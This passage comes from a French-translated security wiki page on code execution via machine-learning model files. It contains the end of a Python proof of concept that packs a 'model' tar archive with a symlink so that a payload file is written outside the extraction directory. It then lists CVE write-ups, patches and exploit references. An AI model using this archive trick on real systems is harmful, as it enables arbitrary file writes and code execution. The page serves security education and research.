    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>Analyse approfondie : désérialisation de .keras et recherche de gadgets

Pour un guide détaillé sur les mécanismes internes de .keras, l’exécution de code à distance via la couche Lambda, le problème d’importation arbitraire dans les versions ≤ 3.8 et la recherche de gadgets après correctif dans la liste d’autorisation, consultez :


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Blog d’OffSec – « CVE-2024-12029 – Désérialisation de données non fiables dans InvokeAI »](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [Commit du correctif d’InvokeAI 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Documentation du module Metasploit de Rapid7](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – considérations de sécurité pour torch.load](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [Blog de ZDI – CVE-2025-23298 : obtenir l’exécution de code à distance dans NVIDIA Merlin](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [Avis de ZDI : ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Commit du correctif de Transformers4Rec b7eaea5 (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [Chargeur vulnérable avant le correctif (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [PoC d’un point de contrôle malveillant (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [Chargeur après le correctif (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Transformers de Hugging Face](https://github.com/huggingface/transformers)
- [12] [Unit 42 – Exécution de code à distance avec les formats et bibliothèques modernes d’IA/AA](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Documentation de Hydra sur instantiate](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Commit de la liste de blocage de Hydra (avertissement concernant l’exécution de code à distance)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research – De l’injection SQL à l’exécution de code à distance : exploitation du point de contrôle de LangGraph](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [Transformer les vulnérabilités Archive Slip en primes de grande valeur dans l’IA/AA](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Avis de Snyk et preuve de concept PyFunc – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [Source MLflow – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [API REST MLflow – points de terminaison de téléchargement et de téléversement des artefacts](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB : SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Taxonomie d’évasion des scanners statiques MLTracer de Binarly](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – Détection des modèles malveillants avec MLTracer](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [Implémentation de `_load_from_bytes` du stockage PyTorch](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [Correspondance de compatibilité de `find_class` de pickle dans CPython](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [Correspondance d’importation `_compat_pickle` de CPython](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [API torch.load de PyTorch](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Module d’accès HTTP de Nginx : règles allow/deny appliquées à la première correspondance](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
